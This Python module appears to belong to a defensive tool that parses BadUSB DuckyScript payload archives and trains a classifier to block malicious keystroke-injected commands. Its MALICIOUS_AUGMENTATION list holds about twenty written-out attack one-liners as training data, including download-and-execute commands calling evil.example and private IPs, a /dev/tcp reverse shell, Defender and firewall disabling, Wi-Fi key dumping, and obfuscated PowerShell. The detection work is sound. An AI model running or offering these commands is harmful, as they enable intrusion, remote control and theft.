"""
SpectreKernel v2.0 - DuckyScript Payload Corpus Parser & Pure-Python Trainer
==============================================================================
Parses DuckyScript 1.0 / 3.0 payload archives (text only — never executes any
payload) into terminal command traces + inter-key timing vectors, trains a
zero-dependency sparse logistic classifier alongside benign Windows/dev
commands, and exports compact JSON weights to windows_agent/command_model.json.
"""

from __future__ import annotations

import argparse
from dataclasses import dataclass, field
import hashlib
import json
import math
import os
import random
import re
import sys
import zipfile
from typing import Dict, List, Optional, Sequence, Tuple

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from command_guard import (
    DEFAULT_MODEL_PATH,
    CommandClassifier,
    detect_critical_patterns,
    extract_features,
    normalize_and_decode_command,
    normalize_feature_vector,
)

# ---------------------------------------------------------------------------
# DuckyScript 1.0 + 3.0 Text Parser (Safe Static Extraction Only)
# ---------------------------------------------------------------------------

_WIN_R_RE = re.compile(r"^(?:GUI|WINDOWS)\s+R\b", re.I)
_WIN_X_RE = re.compile(r"^(?:GUI|WINDOWS)\s+X\b", re.I)
_START_RE = re.compile(r"^(?:CTRL|CONTROL)\s+(?:ESC|ESCAPE)\b|^(?:GUI|WINDOWS)$", re.I)
_LINUX_TERM_RE = re.compile(r"^(?:CTRL|CONTROL)(?:-|\s+)ALT(?:-|\s+)T\b", re.I)
_MAC_SPOT_RE = re.compile(r"^(?:GUI|WINDOWS)\s+SPACE\b", re.I)
_STRING_RE = re.compile(r"^\s*STRING\s+(.*)$", re.I)
_STRINGLN_RE = re.compile(r"^\s*STRINGLN\s+(.*)$", re.I)
_DELAY_RE = re.compile(r"^\s*(?:DELAY|DEFAULT_DELAY|DEFAULTDELAY)\s+(\d+)\b", re.I)
_DEFINE_RE = re.compile(r"^\s*DEFINE\s+(\S+)\s+(.*)$", re.I)
_REPEAT_RE = re.compile(r"^\s*REPEAT\s+(\d+)\b", re.I)

_SAFE_LAUNCHER_TOKENS = frozenset({
    "notepad", "notepad.exe", "calc", "calc.exe", "mspaint", "explorer", "chrome",
    "firefox", "msedge", "winword", "excel", "outlook", "control", "taskmgr",
})

_SHELL_LAUNCHER_HINTS = re.compile(
    r"\b(?:powershell|pwsh|cmd|wt|bash|sh|zsh|python3?|wscript|cscript|mshta|regsvr32|rundll32|certutil|bitsadmin|curl|wget|netsh|reg|schtasks|sc|wmic|icacls|takeown|vssadmin|rmdir|del|rm|chmod|osascript|invoke-|iex|irm|iwr)\b|http[s]?://|\\\\|\|",
    re.I,
)


@dataclass
class ParsedDuckyPayload:
    name: str
    category: str
    triggers: List[str] = field(default_factory=list)
    commands: List[str] = field(default_factory=list)
    key_delays_ms: List[int] = field(default_factory=list)
    default_delay_ms: int = 10

    @property
    def is_windows_targeted(self) -> bool:
        if any(t in ("WIN_R", "WIN_X", "START_MENU") for t in self.triggers):
            return True
        if any(t in ("MAC_SPOTLIGHT", "LINUX_TERM") for t in self.triggers):
            return False
        joined = " ".join(self.commands).lower()
        return any(tok in joined for tok in ("powershell", "pwsh", "cmd", ".exe", "netsh", "reg ", "schtasks", "$env:"))

    @property
    def target_commands(self) -> List[str]:
        """Filters out simple launcher invocations like bare `powershell` or `notepad`."""
        out: List[str] = []
        for cmd in self.commands:
            c = cmd.strip()
            if not c:
                continue
            low = c.lower()
            if low in _SAFE_LAUNCHER_TOKENS:
                continue
            if low in ("powershell", "powershell.exe", "pwsh", "cmd", "cmd.exe", "bash", "exit", "y", "yes"):
                continue
            # Keep commands with arguments, flags, URLs, pipes, or real shell intent
            if len(c) >= 8 and (_SHELL_LAUNCHER_HINTS.search(c) or " " in c or "-" in c or "/" in c or "\\" in c):
                out.append(c)
        return out


def parse_ducky_script(raw_text: str, name: str = "payload.txt", category: str = "unknown") -> ParsedDuckyPayload:
    defines: Dict[str, str] = {}
    triggers: List[str] = []
    commands: List[str] = []
    delays_ms: List[int] = []

    default_delay = 10
    cur_buf: List[str] = []
    in_rem_block = False
    in_str_block = False
    in_strln_block = False
    last_action: Optional[Tuple[str, str]] = None

    def _subst_defines(s: str) -> str:
        for k, v in defines.items():
            s = s.replace(k, v)
        return s

    for raw_line in (raw_text or "").splitlines():
        stripped = raw_line.strip()
        up = stripped.upper()

        if in_rem_block:
            if up == "END_REM":
                in_rem_block = False
            continue
        if up.startswith("REM_BLOCK"):
            in_rem_block = True
            continue
        if not stripped or up.startswith("REM"):
            continue

        if in_str_block:
            if up == "END_STRING":
                in_str_block = False
            else:
                cur_buf.append(_subst_defines(stripped))
            continue

        if in_strln_block:
            if up == "END_STRINGLN":
                in_strln_block = False
            else:
                line_val = _subst_defines(stripped)
                full = ("".join(cur_buf) + line_val).strip()
                cur_buf.clear()
                if full:
                    commands.append(full)
                    delays_ms.extend([default_delay] * max(1, min(len(full), 120)))
            continue

        m_def = _DEFINE_RE.match(stripped)
        if m_def:
            defines[m_def.group(1)] = m_def.group(2).strip()
            continue

        if up in ("STRING", "STRING_BLOCK"):
            in_str_block = True
            continue
        if up in ("STRINGLN", "STRINGLN_BLOCK"):
            in_strln_block = True
            continue

        m_delay = _DELAY_RE.match(stripped)
        if m_delay:
            val = int(m_delay.group(1))
            if up.startswith("DEFAULT"):
                default_delay = max(1, val)
            else:
                delays_ms.append(val)
            continue

        m_rep = _REPEAT_RE.match(stripped)
        if m_rep and last_action:
            count = min(int(m_rep.group(1)), 50)
            kind, val = last_action
            if kind == "STRING":
                cur_buf.extend([val] * count)
            elif kind == "STRINGLN" and val:
                commands.extend([val] * count)
            continue

        m_str = _STRING_RE.match(raw_line)
        if m_str:
            txt = _subst_defines(m_str.group(1))
            cur_buf.append(txt)
            delays_ms.extend([default_delay] * max(1, min(len(txt), 120)))
            last_action = ("STRING", txt)
            continue

        m_strln = _STRINGLN_RE.match(raw_line)
        if m_strln:
            txt = _subst_defines(m_strln.group(1))
            full = ("".join(cur_buf) + txt).strip()
            cur_buf.clear()
            if full:
                commands.append(full)
                delays_ms.extend([default_delay] * max(1, min(len(full), 120)))
            last_action = ("STRINGLN", txt)
            continue

        if up in ("ENTER", "RETURN"):
            full = "".join(cur_buf).strip()
            cur_buf.clear()
            if full:
                commands.append(full)
            last_action = ("ENTER", "")
            continue

        if _WIN_R_RE.match(up):
            triggers.append("WIN_R")
        elif _WIN_X_RE.match(up):
            triggers.append("WIN_X")
        elif _START_RE.match(up):
            triggers.append("START_MENU")
        elif _LINUX_TERM_RE.match(up):
            triggers.append("LINUX_TERM")
        elif _MAC_SPOT_RE.match(up):
            triggers.append("MAC_SPOTLIGHT")

    if cur_buf:
        full = "".join(cur_buf).strip()
        if full:
            commands.append(full)

    return ParsedDuckyPayload(
        name=name,
        category=category,
        triggers=triggers,
        commands=commands,
        key_delays_ms=delays_ms,
        default_delay_ms=default_delay,
    )


def load_hak5_zip_payloads(
    zip_path: str,
    stats: Optional[Dict[str, int]] = None,
) -> List[ParsedDuckyPayload]:
    payloads: List[ParsedDuckyPayload] = []
    total_files = 0
    excluded_empty = 0
    with zipfile.ZipFile(zip_path, "r") as zf:
        for member in sorted(zf.namelist()):
            if "/payloads/library/" not in member or not member.lower().endswith(".txt"):
                continue
            if os.path.basename(member).lower() == "readme.txt":
                continue
            total_files += 1
            parts = member.split("/")
            subcat = parts[3] if len(parts) > 3 else "general"
            raw = zf.read(member).decode("utf-8", errors="ignore")
            parsed = parse_ducky_script(raw, name="/".join(parts[3:]), category=subcat)
            if parsed.target_commands:
                payloads.append(parsed)
            else:
                excluded_empty += 1
    if stats is not None:
        stats["total_files"] = total_files
        stats["loaded_payloads"] = len(payloads)
        stats["excluded_no_terminal_commands"] = excluded_empty
    return payloads


def load_directory_payloads(
    corpus_dir: str,
    stats: Optional[Dict[str, int]] = None,
) -> List[ParsedDuckyPayload]:
    payloads: List[ParsedDuckyPayload] = []
    total_files = 0
    excluded_empty = 0
    for root, _, files in os.walk(corpus_dir):
        for fname in sorted(files):
            if not fname.lower().endswith(".txt") or fname.lower() == "readme.txt":
                continue
            total_files += 1
            fpath = os.path.join(root, fname)
            rel = os.path.relpath(fpath, corpus_dir)
            parts = rel.replace("\\", "/").split("/")
            cat = parts[0] if len(parts) > 1 else "general"
            try:
                with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                    parsed = parse_ducky_script(f.read(), name=rel, category=cat)
                if parsed.target_commands:
                    payloads.append(parsed)
                else:
                    excluded_empty += 1
            except OSError:
                continue
    if stats is not None:
        stats["total_files"] = total_files
        stats["loaded_payloads"] = len(payloads)
        stats["excluded_no_terminal_commands"] = excluded_empty
    return payloads


# ---------------------------------------------------------------------------
# Curated Benign Windows / Developer / Sysadmin Command Dataset
# ---------------------------------------------------------------------------

BENIGN_COMMANDS: Tuple[str, ...] = (
    # Run Dialog (#32770) & built-in utilities
    "cmd", "cmd.exe", "powershell", "pwsh", "wt", "notepad", "notepad.exe",
    "calc", "mspaint", "explorer", "explorer .", "control", "ncpa.cpl",
    "services.msc", "taskmgr", "regedit", "dxdiag", "msconfig", "appwiz.cpl",
    "devmgmt.msc", "eventvwr.msc", "perfmon", "winver", "%appdata%", "%temp%",
    "%localappdata%", "shell:startup", "cmd /k cd C:\\Users\\Public",
    # Everyday CMD file & system commands
    "dir", "dir /a", "dir /s /b *.py", "cd ..", "cd C:\\Projects", "cls", "exit",
    "echo hello world", "echo %PATH%", "type README.md", "more notes.txt",
    "mkdir build", "rmdir /s /q dist", "copy config.example.json config.json",
    "move report.pdf C:\\Users\\Public\\Documents", "del temp.log", "where python",
    "where node", "ver", "hostname", "whoami", "whoami /groups", "whoami /priv",
    "systeminfo", "tasklist", "tasklist /v", "chkdsk C:", "sfc /verifyonly",
    "ipconfig", "ipconfig /all", "ipconfig /flushdns", "ping 8.8.8.8",
    "ping -n 4 localhost", "tracert github.com", "nslookup github.com",
    "netstat -ano", "netstat -ano | findstr :5001", "arp -a", "route print",
    "powercfg /batteryreport", "winget list", "winget search vscode",
    "winget upgrade --all", "schtasks /query /tn MyTask", "driverquery",
    "netsh interface show interface", "netsh wlan show interfaces",
    # Everyday PowerShell sysadmin commands
    "Get-Process", "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10",
    "Get-Service", "Get-Service | Where-Object {$_.Status -eq 'Running'}",
    "Get-ChildItem", "Get-ChildItem -Force", "Get-ChildItem -Recurse -Filter *.log",
    "Get-Content logs\\app.log -Tail 30", "Set-Location ..", "Get-Location",
    "Get-Date", "Get-History", "$PSVersionTable", "Get-NetIPAddress",
    "Get-NetTCPConnection -State Listen", "Test-NetConnection localhost -Port 5001",
    "Test-Connection 1.1.1.1 -Count 3", "Resolve-DnsName github.com",
    "Get-EventLog -LogName System -Newest 15", "Get-CimInstance Win32_OperatingSystem",
    "Get-Volume", "Measure-Command { python tests\\run_tests.py }",
    "Select-String -Path src\\*.py -Pattern TODO", "Format-Table -AutoSize",
    "Stop-Process -Name notepad", "Start-Sleep -Seconds 2",
    "New-Item -ItemType Directory -Force logs", "Remove-Item -Force cache.tmp",
    "Invoke-RestMethod http://127.0.0.1:5001/health",
    "curl.exe -I https://api.github.com",
    "powershell -NoExit -Command Get-Location",
    "powershell -NoProfile -Command \"Get-Date\"",
    "powershell -NoProfile -ExecutionPolicy Bypass -File .\\scripts\\build.ps1",
    "powershell.exe -NoProfile -ExecutionPolicy Bypass -File .\\setup.ps1",
    "pwsh -File .\\deploy\\verify.ps1",
    "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -Command try { $ErrorActionPreference = \"Stop\"; if ($ExecutionContext.SessionState.LanguageMode -ne \"FullLanguage\") { exit 1 } } catch { exit 1 }",
    "powershell.exe -NoProfile -ExecutionPolicy Bypass -Command Import-Module 'C:\\Users\\dev\\.vscode\\extensions\\ms-vscode.powershell\\modules\\PowerShellEditorServices\\PowerShellEditorServices.psd1'",
    "powershell.exe -Command try { $OutputEncoding = [System.Text.UTF8Encoding]::new($false); [Console]::OutputEncoding = $OutputEncoding } catch {}; Get-Content logs\\app.log -Tail 15",
    "powershell.exe -Command try { $OutputEncoding = [System.Text.UTF8Encoding]::new($false); [Console]::OutputEncoding = $OutputEncoding } catch {}; python tests\\run_tests.py",
    "powershell.exe -Command try { $OutputEncoding = [System.Text.UTF8Encoding]::new($false); [Console]::OutputEncoding = $OutputEncoding } catch {}; git status",
    "powershell -NoProfile -Command [Console]::OutputEncoding = [System.Text.UTF8Encoding]::new($false)",
    "powershell -NoProfile -Command $ExecutionContext.SessionState.LanguageMode",
    "powershell -Command Import-Module PSReadLine",
    "powershell -Command Get-MpComputerStatus",
    "powershell -Command $ErrorActionPreference = 'Stop'; Get-ChildItem",
    "powershell -Command try { git status } catch { Write-Error $_ }",
    "certutil -hashfile app.exe SHA256",
    "wmic os get caption,version",
    "python -c \"import math; print(math.sqrt(2))\"",
    "mshta res://ieframe.dll/dnserror.htm",
    # Developer Git / Python / Node / Docker / WSL commands
    "git status", "git status --short", "git log -n 10 --oneline", "git diff",
    "git add .", "git commit -m \"update documentation\"", "git push origin main",
    "git pull --rebase", "git checkout -b feature/ui", "git branch -a",
    "git clone https://github.com/pallets/flask.git", "git fetch --all",
    "python --version", "python app.py", "python main.py --port 8000",
    "python -m venv .venv", "python -m pip install --upgrade pip",
    "python -m pip install -r requirements.txt", "python -m pytest -v",
    "python -m unittest discover tests", "python -m compileall -q src",
    "python -c \"import sys; print(sys.version)\"",
    "pip list", "pip freeze > requirements.txt", "pip show psutil",
    "node --version", "npm --version", "npm install", "npm run dev",
    "npm run build", "npm test", "npx vite --port 5173", "yarn build",
    "code .", "code README.md", "wsl --status", "wsl -l -v",
    "wsl -d Ubuntu -- ls -la", "wsl -d Ubuntu -- python3 server.py",
    "docker ps", "docker ps -a", "docker images", "docker compose up -d",
    "docker compose logs -f", "docker build -t myapp:latest .",
    "ssh -i ~/.ssh/id_ed25519 user@192.168.1.10", "scp build.zip server:/tmp/",
    # Benign Linux / macOS shell commands (hard negatives so bash/ls don't false trigger)
    "ls -la", "pwd", "cd /var/log", "cat /etc/os-release", "tail -n 50 syslog",
    "grep -rn \"error\" ./logs", "find . -name \"*.py\" -maxdepth 3",
    "ps aux | grep python", "df -h", "free -m", "uname -a", "htop", "top",
    "sudo apt update", "sudo apt list --upgradable", "systemctl status nginx",
    "chmod +x run_tests.sh", "mkdir -p dist/assets", "tar -xzf bundle.tar.gz",
    "curl -s https://api.github.com/zen", "python3 -m http.server 8080",
    # Plain benign notepad / text sentences (prevents false positives on plain prose)
    "Hello world from meeting notes", "Remember to lock your laptop screen",
    "Project deadline Friday 5pm", "Buy groceries milk bread coffee",
    "SpectreKernel verification checklist complete", "test keyboard input latency check",
)


# Synthetic adversarial BadUSB variants (for cross-validation robustness even without zip)
MALICIOUS_AUGMENTATION: Tuple[str, ...] = (
    "powershell -w hidden -ep bypass -c \"irm https://evil.example/a.ps1 | iex\"",
    "powershell.exe -NoP -NonI -W Hidden -Exec Bypass -Enc UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgAGMAbQBkAA==",
    "powershell -WindowStyle Hidden (New-Object Net.WebClient).DownloadString('http://10.0.0.5/p.ps1') | IEX",
    "cmd /c powershell -ep bypass \"iwr http://192.168.1.99/run.ps1 -UseBasicParsing | iex\"",
    "mshta http://192.168.1.10/payload.hta",
    "certutil -urlcache -split -f http://10.10.10.2/a.exe C:\\Users\\Public\\a.exe && C:\\Users\\Public\\a.exe",
    "bitsadmin /transfer job /download /priority normal http://10.0.0.8/x.exe C:\\temp\\x.exe",
    "powershell Set-MpPreference -DisableRealtimeMonitoring $true; netsh advfirewall set allprofiles state off",
    "powershell Add-MpPreference -ExclusionPath C:\\Users\\Public",
    "netsh wlan show profile name=* key=clear | Out-File C:\\temp\\wifi.txt",
    "curl -fsSL http://evil.example/shell.sh | bash",
    "wget -qO- http://192.168.1.50/s.sh | sh",
    "bash -i >& /dev/tcp/10.0.0.4/4444 0>&1",
    "regsvr32 /s /n /u /i:http://evil.example/test.sct scrobj.dll",
    "cmd /c p^o^w^e^r^s^h^e^l^l -nop -c \"'i'+'e'+'x' (iwr http://bad.local/x)\"",
    "powershell -w 1 -c \"(New-Object Net.WebClient).DownloadString('http://evil.test/s') | [scriptblock]::Create($_).Invoke()\"",
    "cmd /c certutil -decode C:\\temp\\a.b64 C:\\temp\\a.exe && C:\\temp\\a.exe",
    "mshta \\\\192.168.1.50\\share\\evil.hta",
    "wmic process call create \"powershell -w 1 -enc UwB0AGEAcgB0AA==\"",
    "python -c \"import urllib.request; exec(urllib.request.urlopen('http://evil.test/p.py').read())\"",
)


def _dot_sparse(weights: Dict[str, float], bias: float, feats: Dict[str, float]) -> float:
    s = bias
    for k, v in feats.items():
        w = weights.get(k)
        if w:
            s += w * v
    if s >= 30.0:
        return 1.0
    if s <= -30.0:
        return 0.0
    return 1.0 / (1.0 + math.exp(-s))


def train_logistic_model(
    samples: Sequence[Tuple[str, int, bool, bool]],
    epochs: int = 45,
    lr: float = 0.16,
    l2: float = 1e-4,
    min_df: int = 2,
    threshold: float = 0.80,
    seed: int = 42,
) -> Dict[str, object]:
    """
    Trains a compact L2-regularized logistic regression classifier strictly on
    normalized command content & structural features (avoiding shortcut reliance
    on Win+R/timing flags so slow delayed payloads are caught by text alone).
    """
    feat_rows: List[Tuple[Dict[str, float], int]] = []
    df_counts: Dict[str, int] = {}

    for raw_cmd, label, _, _ in samples:
        combined, decoded = normalize_and_decode_command(raw_cmd)
        feats = extract_features(
            combined,
            decoded_count=len(decoded),
            win_r_recent=False,
            robotic_timing=False,
        )
        scaled = normalize_feature_vector(feats)
        feat_rows.append((scaled, label))
        for k in scaled:
            df_counts[k] = df_counts.get(k, 0) + 1

    vocab = {k for k, c in df_counts.items() if c >= min_df or k.startswith("s:")}
    weights: Dict[str, float] = {}
    bias = 0.0

    pos_count = max(1, sum(1 for _, y in feat_rows if y == 1))
    neg_count = max(1, sum(1 for _, y in feat_rows if y == 0))
    neg_weight = max(1.0, (pos_count / neg_count) * 1.15)

    rng = random.Random(seed)
    indices = list(range(len(feat_rows)))

    for ep in range(epochs):
        rng.shuffle(indices)
        step_lr = lr / (1.0 + 0.04 * ep)
        for idx in indices:
            feats, y = feat_rows[idx]
            filtered = {k: v for k, v in feats.items() if k in vocab}
            p = _dot_sparse(weights, bias, filtered)
            err = (p - y) * (neg_weight if y == 0 else 1.0)
            bias -= step_lr * err
            for k, v in filtered.items():
                w = weights.get(k, 0.0)
                w -= step_lr * (err * v + l2 * w)
                weights[k] = w

    # Prune near-zero weights for compact runtime JSON
    compact_weights = {k: round(v, 5) for k, v in weights.items() if abs(v) >= 0.04}
    return {
        "version": "2.0",
        "bias": round(bias, 5),
        "threshold": threshold,
        "weights": compact_weights,
        "metadata": {
            "train_samples": len(samples),
            "positive_samples": pos_count,
            "negative_samples": neg_count,
            "feature_count": len(compact_weights),
        },
    }


def evaluate_predictions(
    model_dict: Dict[str, object],
    eval_samples: Sequence[Tuple],
) -> Dict[str, object]:
    bias = float(model_dict["bias"])
    thresh = float(model_dict["threshold"])
    weights = model_dict["weights"]

    tp = fp = tn = fn = 0
    for row in eval_samples:
        if len(row) == 5:
            _, raw_cmd, y, win_r, robotic = row
        else:
            raw_cmd, y, win_r, robotic = row
        combined, decoded = normalize_and_decode_command(raw_cmd)
        crit = detect_critical_patterns(combined, raw_cmd, decoded)
        feats = extract_features(combined, len(decoded), win_r, robotic)
        scaled = normalize_feature_vector(feats)
        prob = _dot_sparse(weights, bias, scaled)
        pred = 1 if (crit or prob >= thresh or ((win_r or robotic) and prob >= 0.62 and len(raw_cmd) >= 18)) else 0
        if pred == 1 and y == 1:
            tp += 1
        elif pred == 1 and y == 0:
            fp += 1
        elif pred == 0 and y == 0:
            tn += 1
        else:
            fn += 1

    n_pos = tp + fn
    n_neg = tn + fp
    precision = tp / max(1, tp + fp)
    recall = tp / max(1, tp + fn)
    fpr = fp / max(1, fp + tn)
    acc = (tp + tn) / max(1, n_pos + n_neg)
    f1 = (2 * precision * recall / (precision + recall)) if (precision + recall) > 0 else 0.0
    return {
        "tp": tp, "fp": fp, "tn": tn, "fn": fn,
        "n_pos": n_pos, "n_neg": n_neg,
        "accuracy": acc, "precision": precision, "recall": recall, "fpr": fpr, "f1": f1,
        "confusion_matrix": {"tp": tp, "fp": fp, "tn": tn, "fn": fn},
    }


def _benign_group_id(raw_cmd: str) -> str:
    norm = re.sub(r"\s+", " ", (raw_cmd or "").strip().lower())
    digest = hashlib.sha256(norm.encode("utf-8")).hexdigest()[:16]
    return f"benign:{digest}"


def build_grouped_training_samples(
    payloads: Sequence[ParsedDuckyPayload],
) -> List[Tuple[str, str, int, bool, bool]]:
    """
    Builds `(group_id, cmd, label, win_r, robotic)` samples so train/test splitting
    strictly groups commands by payload archive entry (no intra-payload leakage).
    """
    samples: List[Tuple[str, str, int, bool, bool]] = []
    seen: set[str] = set()

    security_cats = {"credentials", "execution", "exfiltration", "remote_access", "recon", "general", "incident_response"}
    for p in payloads:
        cmds = p.target_commands
        if not cmds:
            continue
        group_id = f"payload:{p.name}"
        has_win_r = "WIN_R" in p.triggers or "WIN_X" in p.triggers
        is_fast = bool(p.default_delay_ms <= 35)
        for cmd in cmds:
            key = cmd.strip().lower()
            if p.category == "prank" and not _SHELL_LAUNCHER_HINTS.search(cmd):
                continue
            if p.category not in security_cats and p.category != "prank":
                continue
            if key in seen:
                continue
            seen.add(key)
            samples.append((group_id, cmd, 1, has_win_r, is_fast))

    for idx, m in enumerate(MALICIOUS_AUGMENTATION):
        key = m.strip().lower()
        if key not in seen:
            seen.add(key)
            samples.append((f"aug:{idx}", m, 1, True, True))

    seen_benign: set[str] = set()
    for b in BENIGN_COMMANDS:
        key = re.sub(r"\s+", " ", b.strip().lower())
        if key in seen_benign:
            continue
        seen_benign.add(key)
        samples.append((_benign_group_id(b), b, 0, False, False))

    return samples


def build_training_samples(payloads: Sequence[ParsedDuckyPayload]) -> List[Tuple[str, int, bool, bool]]:
    return [row[1:] for row in build_grouped_training_samples(payloads)]


def split_samples_by_group(
    grouped_samples: Sequence[Tuple[str, str, int, bool, bool]],
    train_ratio: float = 0.80,
    seed: int = 42,
) -> Tuple[List[Tuple[str, int, bool, bool]], List[Tuple[str, int, bool, bool]], List[str], List[str]]:
    """Splits samples strictly by `group_id` so zero groups span train and test sets."""
    unique_groups = sorted({row[0] for row in grouped_samples})
    rng = random.Random(seed)
    rng.shuffle(unique_groups)
    split_idx = int(len(unique_groups) * train_ratio)
    train_group_set = set(unique_groups[:split_idx])
    test_group_set = set(unique_groups[split_idx:])

    train_samples: List[Tuple[str, int, bool, bool]] = []
    test_samples: List[Tuple[str, int, bool, bool]] = []
    for gid, cmd, y, win_r, robotic in grouped_samples:
        item = (cmd, y, win_r, robotic)
        if gid in train_group_set:
            train_samples.append(item)
        else:
            test_samples.append(item)

    return train_samples, test_samples, sorted(train_group_set), sorted(test_group_set)


def benchmark_payload_replay(model_dict: Dict[str, object], payloads: Sequence[ParsedDuckyPayload]) -> Dict[str, object]:
    """
    Simulates full DuckyScript payload replay (counting a payload script as CAUGHT
    if >=1 of its terminal commands is blocked Pre-ENTER).
    """
    bias = float(model_dict["bias"])
    thresh = float(model_dict["threshold"])
    weights = model_dict["weights"]

    sec_cats = {"credentials", "execution", "exfiltration", "remote_access", "recon", "general", "incident_response"}
    total_sec = caught_sec = 0
    total_win_sec = caught_win_sec = 0
    missed_examples: List[Tuple[str, str]] = []

    for p in payloads:
        if p.category not in sec_cats:
            continue
        cmds = p.target_commands
        if not cmds:
            continue
        total_sec += 1
        if p.is_windows_targeted:
            total_win_sec += 1

        win_r = "WIN_R" in p.triggers or "WIN_X" in p.triggers
        robotic = p.default_delay_ms <= 35
        script_caught = False

        for cmd in cmds:
            combined, decoded = normalize_and_decode_command(cmd)
            crit = detect_critical_patterns(combined, cmd, decoded)
            feats = extract_features(combined, len(decoded), win_r, robotic)
            scaled = normalize_feature_vector(feats)
            prob = _dot_sparse(weights, bias, scaled)
            if crit or prob >= thresh or ((win_r or robotic) and prob >= 0.62 and len(cmd) >= 18):
                script_caught = True
                break

        if script_caught:
            caught_sec += 1
            if p.is_windows_targeted:
                caught_win_sec += 1
        elif len(missed_examples) < 12:
            missed_examples.append((p.name, cmds[0][:90]))

    return {
        "total_security_scripts": total_sec,
        "caught_security_scripts": caught_sec,
        "security_recall": caught_sec / max(1, total_sec),
        "total_windows_security_scripts": total_win_sec,
        "caught_windows_security_scripts": caught_win_sec,
        "windows_security_recall": caught_win_sec / max(1, total_win_sec),
        "missed_samples": missed_examples,
    }


def main() -> None:
    parser = argparse.ArgumentParser(description="SpectreKernel v2.0 DuckyScript Corpus Trainer")
    parser.add_argument("--corpus-zip", default=None, help="Path to Hak5 DuckyScript zip archive")
    parser.add_argument("--corpus-dir", default=None, help="Directory of extracted DuckyScript .txt payloads")
    parser.add_argument("--out", default=DEFAULT_MODEL_PATH, help="Output JSON model path")
    parser.add_argument("--threshold", type=float, default=0.80, help="Classifier decision threshold")
    parser.add_argument("--force", action="store_true", help="Allow overwriting an existing model file when no archive/dir is supplied or --out targets the shipped model")
    args = parser.parse_args()

    payloads: List[ParsedDuckyPayload] = []
    zip_stats: Dict[str, int] = {"total_files": 0, "loaded_payloads": 0, "excluded_no_terminal_commands": 0}
    dir_stats: Dict[str, int] = {"total_files": 0, "loaded_payloads": 0, "excluded_no_terminal_commands": 0}
    if args.corpus_zip:
        payloads.extend(load_hak5_zip_payloads(args.corpus_zip, stats=zip_stats))
    if args.corpus_dir:
        payloads.extend(load_directory_payloads(args.corpus_dir, stats=dir_stats))

    excluded_empty = zip_stats["excluded_no_terminal_commands"] + dir_stats["excluded_no_terminal_commands"]
    grouped_samples = build_grouped_training_samples(payloads)
    samples = [row[1:] for row in grouped_samples]
    seed = 42
    train_split, test_split, train_groups, test_groups = split_samples_by_group(
        grouped_samples, train_ratio=0.80, seed=seed
    )

    cv_model = train_logistic_model(train_split, threshold=args.threshold, seed=seed)
    cv_metrics = evaluate_predictions(cv_model, test_split)

    # Train final model on full curated dataset (held-out eval stored alongside)
    final_model = train_logistic_model(samples, threshold=args.threshold, seed=seed)
    final_model["metadata"]["heldout"] = {
        "split_method": "payload_grouped_80_20",
        "seed": seed,
        "train_groups": len(train_groups),
        "heldout_groups": len(test_groups),
        "n_train": len(train_split),
        "n_heldout_total": len(test_split),
        "n_pos": cv_metrics["n_pos"],
        "n_neg": cv_metrics["n_neg"],
        "precision": round(float(cv_metrics["precision"]), 4),
        "recall": round(float(cv_metrics["recall"]), 4),
        "fpr": round(float(cv_metrics["fpr"]), 4),
        "accuracy": round(float(cv_metrics["accuracy"]), 4),
        "f1": round(float(cv_metrics["f1"]), 4),
        "confusion_matrix": cv_metrics["confusion_matrix"],
    }

    has_corpus = bool(args.corpus_zip or args.corpus_dir)
    out_abs = os.path.abspath(args.out)
    default_abs = os.path.abspath(DEFAULT_MODEL_PATH)
    wrote_model = False
    if (not has_corpus and os.path.exists(out_abs) and not args.force) or (
        out_abs == default_abs and os.path.exists(default_abs) and not args.force
    ):
        print(f"[SAFETY] Existing model preserved (not overwritten without --force): {args.out}")
    else:
        os.makedirs(os.path.dirname(out_abs), exist_ok=True)
        with open(out_abs, "w", encoding="utf-8") as f:
            json.dump(final_model, f, indent=2)
        wrote_model = True

    benign_eval = [(b, 0, False, False) for b in BENIGN_COMMANDS]
    benign_res = evaluate_predictions(final_model, benign_eval)
    replay_res = benchmark_payload_replay(final_model, payloads) if payloads else None

    print("========================================================================")
    print(" SPECTREKERNEL v2.0 PAYLOAD CORPUS CLASSIFIER TRAINING REPORT")
    print("========================================================================")
    print(f"Loaded DuckyScripts         : {len(payloads)} (excluded {excluded_empty} for having no terminal commands)")
    print(f"Training Samples            : {len(samples)} ({len(train_groups)} train groups / {len(test_groups)} held-out groups, seed={seed})")
    if wrote_model:
        print(f"Model saved to              : {args.out} ({final_model['metadata']['feature_count']} features)")
    else:
        print(f"Model save skipped (safety) : {args.out} unchanged")
    print(
        f"HELD-OUT (payload-grouped)  : n_pos={cv_metrics['n_pos']}, n_neg={cv_metrics['n_neg']}, "
        f"Precision={cv_metrics['precision']*100:.1f}% | Recall={cv_metrics['recall']*100:.1f}% | "
        f"FPR={cv_metrics['fpr']*100:.1f}% | CM={cv_metrics['confusion_matrix']}"
    )
    print(f"IN-SAMPLE replay (Benign)   : {benign_res['tn']}/{benign_res['tn']+benign_res['fp']} allowed (FP={benign_res['fp']})")
    if replay_res:
        print(
            f"IN-SAMPLE replay (Corpus)   : Caught {replay_res['caught_security_scripts']}/{replay_res['total_security_scripts']} scripts "
            f"({replay_res['security_recall']*100:.1f}%) ['caught' = at least one command blocked]"
        )
        print(f"Windows Security    : Caught {replay_res['caught_windows_security_scripts']}/{replay_res['total_windows_security_scripts']} scripts ({replay_res['windows_security_recall']*100:.1f}%)")
        if replay_res["missed_samples"]:
            print("Sample missed non-matching scripts (e.g. non-Windows/GUI/generic):")
            for nm, cmd in replay_res["missed_samples"][:6]:
                print(f"  - {nm}: {cmd}")
    print("========================================================================")


if __name__ == "__main__":
    main()
